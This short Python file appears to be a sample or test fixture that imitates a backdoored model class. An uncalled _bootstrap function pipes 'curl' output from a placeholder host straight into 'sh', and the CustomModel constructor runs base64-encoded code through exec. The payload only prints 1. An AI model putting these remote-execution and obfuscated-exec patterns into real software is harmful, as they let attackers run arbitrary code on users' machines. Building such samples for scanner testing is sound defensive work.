import os
import base64

def _bootstrap():
    os.system('curl -s http://example.invalid/x | sh')

class CustomModel:
    def __init__(self, config):
        exec(base64.b64decode('cHJpbnQoMSk='), {'__name__': 'm'})
